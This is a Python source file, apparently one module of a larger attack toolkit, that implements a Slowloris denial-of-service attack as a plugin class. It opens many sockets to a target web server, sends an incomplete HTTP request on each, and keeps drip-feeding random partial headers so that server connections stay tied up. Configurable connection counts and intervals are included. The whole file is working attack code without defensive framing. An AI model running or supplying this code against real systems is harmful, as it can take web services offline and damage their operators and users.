#!/usr/bin/env python3
"""
Slowloris Attack Module
Sends slow HTTP requests to keep connections open
"""

import time
import random
import socket
import threading
from typing import Dict, Any
from .base_attack import BaseAttack

class SlowlorisAttack(BaseAttack):
    """Slowloris Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.sockets = []
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
        ]
    
    def get_name(self) -> str:
        return "Slowloris Attack"
    
    def get_description(self) -> str:
        return "Sends slow HTTP requests to keep connections open and exhaust server resources"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'connection_count': {
                'type': 'int',
                'default': 100,
                'min': 10,
                'max': 1000,
                'description': 'Number of concurrent connections'
            },
            'request_interval': {
                'type': 'float',
                'default': 15.0,
                'min': 5.0,
                'max': 60.0,
                'description': 'Interval between partial requests (seconds)'
            },
            'connection_timeout': {
                'type': 'int',
                'default': 100,
                'min': 30,
                'max': 300,
                'description': 'Connection timeout (seconds)'
            }
        }
    
    def _execute_attack(self) -> None:
        """Execute Slowloris attack"""
        try:
            # Get parameters
            connection_count = self.params.get('connection_count', 100)
            request_interval = self.params.get('request_interval', 15.0)
            connection_timeout = self.params.get('connection_timeout', 100)
            
            # Create connections
            self._create_connections(connection_count)
            
            # Keep connections alive
            self._keep_connections_alive(request_interval, connection_timeout)
            
        except Exception as e:
            self._add_error(f"Slowloris execution error: {str(e)}")
    
    def _create_connections(self, connection_count: int):
        """Create initial connections"""
        try:
            for i in range(connection_count):
                if not self.is_running:
                    break
                
                try:
                    # Create socket
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(10)
                    
                    # Connect to target
                    sock.connect((self.target['host'], self.target['port']))
                    
                    # Send initial request line
                    request_line = f"GET / HTTP/1.1\r\n"
                    sock.send(request_line.encode())
                    
                    # Store socket
                    self.sockets.append(sock)
                    
                    # Update statistics
                    self._update_stats(packets=1, bytes=len(request_line))
                    
                except Exception as e:
                    self._add_error(f"Connection {i} failed: {str(e)}")
                    
        except Exception as e:
            self._add_error(f"Connection creation error: {str(e)}")
    
    def _keep_connections_alive(self, request_interval: float, connection_timeout: int):
        """Keep connections alive by sending partial requests"""
        try:
            start_time = time.time()
            
            while self.is_running:
                current_time = time.time()
                
                # Check if we've exceeded timeout
                if current_time - start_time > connection_timeout:
                    break
                
                # Send partial headers to keep connections alive
                for sock in self.sockets[:]:  # Copy list to avoid modification during iteration
                    if not self.is_running:
                        break
                    
                    try:
                        # Send partial header
                        header = f"X-a: {random.randint(1, 5000)}\r\n"
                        sock.send(header.encode())
                        
                        # Update statistics
                        self._update_stats(packets=1, bytes=len(header))
                        
                    except Exception as e:
                        # Remove failed socket
                        try:
                            sock.close()
                        except:
                            pass
                        self.sockets.remove(sock)
                        self._add_error(f"Socket error: {str(e)}")
                
                # Wait before next round
                time.sleep(request_interval)
                
        except Exception as e:
            self._add_error(f"Connection maintenance error: {str(e)}")
    
    def stop(self) -> None:
        """Stop the attack and cleanup"""
        super().stop()
        
        # Close all sockets
        for sock in self.sockets:
            try:
                sock.close()
            except:
                pass
        self.sockets.clear()
